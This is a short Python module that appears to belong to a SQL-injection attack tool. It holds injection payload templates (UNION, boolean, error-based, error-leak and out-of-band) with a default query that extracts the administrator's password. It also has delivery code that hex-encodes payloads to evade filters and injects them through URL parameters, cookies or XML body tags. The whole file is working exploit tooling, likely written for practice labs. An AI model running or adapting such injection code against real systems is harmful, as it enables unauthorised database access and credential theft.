from __future__ import annotations

import re

from ..client import Target

DEFAULT_EXPR = "SELECT password FROM users WHERE username='administrator'"

UNION = "{prefix} UNION SELECT {cols}{tail}{comment}"
BOOL_PLAIN = "{inj}' AND {cond}{comment}"
BOOL_ERROR = (
    "{inj}' AND (SELECT CASE WHEN ({cond}) "
    "THEN {error_expr} ELSE 'a' END{from_dual})='a'{comment}"
)
ERROR_LEAK = "' AND 1={cast}{comment}"
OOB = "{inj}' {suffix}"


def hex_entities(s: str) -> str:
    return "".join(f"&#x{ord(c):x};" for c in s)


def set_tag(body: str, tag: str, value: str) -> str:
    return re.sub(rf"(<{tag}\b[^>]*>).*?(</{tag}>)", rf"\g<1>{value}\g<2>", body, count=1)


def send(target: Target, args, payload: str):
    if getattr(args, "encode", "none") == "hex":
        payload = hex_entities(payload)
    body = getattr(args, "body", None)
    if body:
        content = set_tag(body, args.tag, payload)
        ct = getattr(args, "content_type", "application/xml")
        return target.post(args.path, content=content, headers={"Content-Type": ct})
    cookie = getattr(args, "cookie", None)
    if cookie:
        return target.get(args.path, inject={cookie: payload})
    return target.get(args.path, params={args.param: payload})
